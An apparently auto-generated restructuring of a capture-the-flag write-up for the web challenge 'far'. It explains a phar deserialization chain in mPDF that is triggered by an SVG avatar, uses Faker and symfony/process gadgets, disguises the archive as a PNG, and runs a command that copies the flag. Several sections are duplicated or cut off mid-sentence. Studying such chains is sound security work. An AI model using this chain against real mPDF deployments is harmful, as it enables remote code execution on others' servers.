# far

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-EC440BFB4E4E03E5`
> Repository: PWrWhiteHats/BtS-2026-Writeups
> Original path: web/far/solution/README.md
> Source: https://github.com/PWrWhiteHats/BtS-2026-Writeups/blob/64019cc2850bad31610780ce87689b74d3dc3977/web/far/solution/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `path_traversal`
**Platform:** Unknown
**Difficulty:** 

## Description

Navigating to the website redirects us to /login.php with a generic login screen. Trying typical credentials like admin:admin do not work. Clicking "Sign up" redirects to /register.php. We can register a new account with any credentials, here test:test was used. After loggin in we the new credentials we get redirected to /index.php. We are able to view, create, edit and delete clients and archives for each client. There is also a "Settings" page. Here we can select and update the profile picture. Selecting some random file tells us what conditions have to be met. Successfully updating the avatar changes the displayed image, and we know its URL: The last feature is generatic a PDF report by clicking the "Generate Report" button on the dashboard. The clients data, and the user's username and avatar are included in the generated PDF.

## Concept

Navigating to the website redirects us to /login.php with a generic login screen. Trying typical credentials like admin:admin do not work. Clicking "Sign up" redirects to /register.php. We can register a new account with any credentials, here test:test was used. After loggin in we the new credentials we get redirected to /index.php. We are able to view, create, edit and delete clients and archives for each client. There is also a "Settings" page. Here we can select and update the profile picture. Selecting some random file tells us what conditions have to be met. Successfully updating the avatar changes the displayed image, and we know its URL: The last feature is generatic a PDF report by clicking the "Generate Report" button on the dashboard. The clients data, and the user's username and avatar are included in the generated PDF.

## Objective

Reproduce the documented solution for far and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Enumerating versions and source code
- Enumerating versions and source code (command 2)
- The trigger
- The pivot

## Tools

file, git

## Phases

### exploitation: Enumerating versions and source code

The app's source code and Dockerfile are readable. There are dependencies installed with composer. mpdf is a library used to generate PDFs from HTML. Searching reveals CVE-2019-1000005 affecting much older versions of mpdf (<= 7.1.7) - a phar deserialization vulnerability which can lead to RCE. More searching can bring up these resources: https://medium.com/@brun0ne/rce-via-a-malicious-svg-in-mpdf-216e613b250b (my article disclosing the behavior) https://hackaday.com/2025/11/21/this-week-in-secu

Documented artifact:
RUN composer require mpdf/mpdf:8.2.6 \
    fakerphp/faker:1.12.0 \
    symfony/process:4.1

**Expected:** reveals CVE-2019-1000005 affecting much older versions of mpdf (<= 7.

### exploitation: Enumerating versions and source code (command 2)

The app's source code and Dockerfile are readable. There are dependencies installed with composer. mpdf is a library used to generate PDFs from HTML. Searching reveals CVE-2019-1000005 affecting much older versions of mpdf (<= 7.1.7) - a phar deserialization vulnerability which can lead to RCE. More searching can bring up these resources: https://medium.com/@brun0ne/rce-via-a-malicious-svg-in-mpdf-216e613b250b (my article disclosing the behavior) https://hackaday.com/2025/11/21/this-week-in-secu

```php
// Generate PDF
$mpdf = new \Mpdf\Mpdf(['tempDir' => __DIR__ . '/../tmp', 'debug' => true]);
$mpdf->WriteHTML($html);
$mpdf->Output('revenue_report_' . date('Y-m-d') . '.pdf', 'I');
```

**Expected:** reveals CVE-2019-1000005 affecting much older versions of mpdf (<= 7.

### analysis: The trigger

Let's first look for a trigger. We can check mpdf's dependencies on the packagist website. One of the dependencies is setasign/fpdi. This library has a PdfReader class with this method: We can set the $this->parser property to any object we want, which will cause PHP to try executing cleanUp() on it. This gadget can also be found by building the Dockerfile locally, executing bash in the container, and grepping for destruct and wakeup in the vendor directory.

```php
public function __destruct()
{
    if ($this->parser !== null) {
        /** @noinspection PhpInternalEntityUsedInspection */
        $this->parser->cleanUp();
    }
}
```

### lateral_movement: The pivot

Finding a class with a potentially useful/dangerous cleanUp method is very unlikely. If instead we find a class with a suitable call method, we can use it to pivot. One of the dependencies, Faker, is set to an old version - 1.12.0. The changelog says this about the next patch: Git diff of v1.12.1: This looks like a patch preventing deserialization attacks which use the Generator class as a gadget. The Generator class has these methods: This is a perfect pivot gadget which will allow us to redire

```php
public function __call($method, $attributes)
{
    return $this->format($method, $attributes);
}

// ...

public function format($formatter, $arguments = [])
{
    return call_user_func_array($this->getFormatter($formatter), $arguments);
}

// ...

public function getFormatter($formatter)
{
    if (isset($this->formatters[$formatter])) {
        return $this->formatters[$formatter];
    }

    // ...
}
```

### analysis: The sink

There is another library installed with an old version - symfony/process:4.1. It contains a Process class with has a start method, which executes the $commandline property in a shell.

```php
public function start(callable $callback = null, array $env = [])
{
    // ...
    $this->process = proc_open($commandline, $descriptors, $this->processPipes->pipes, $this->cwd, $envPairs, $options);
    // ...
}
```

### analysis: Building the PHAR archive

We can write a PHP script which generates the malicious PHAR archive with the above gadgets. The script prepends PNG magic bytes to the stub, which makes the resulting file pass MIME type checks.

```bash
$PNG_SIGNATURE = "\x89PNG\r\n\x1a\n";
$phar->setStub($PNG_SIGNATURE . '');
```

### analysis: Malicious SVG

The deserialization will be triggered by a malicious SVG uploaded as a profile picture during the PDF generation. Where PHAR.png will be replaced with the name of the phar archive uploaded earlier. mpdf first checks for the path starting with blacklisted stream wrappers, including phar://, and then performs additional operations on the path, which get rid of the :/ at the beginning. This tricks the library into deserializing the phar, executing the payload.

Documented artifact:

### analysis: Generating the malicious PHAR

The payload is set to a copy the flag into an accessible location. Generating and renaming the file:

```php
// 1. Sink
$cmd = "cp /flag.txt /var/www/html/uploads/";
$process = new \Symfony\Component\Process\Process($cmd);
```

**Expected:** $ php --define phar.readonly=0 generate-phar.php
[-] Generating Payload...
[+] Phar created: poc.phar
[+] Chain: PdfReader -> Faker -> Symfony\Process::run()
$ mv poc.phar poc.png

## Source

- Repository: `PWrWhiteHats/BtS-2026-Writeups`
- Path: `web/far/solution/README.md`
- Commit: `64019cc2850bad31610780ce87689b74d3dc3977`
- URL: https://github.com/PWrWhiteHats/BtS-2026-Writeups/blob/64019cc2850bad31610780ce87689b74d3dc3977/web/far/solution/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
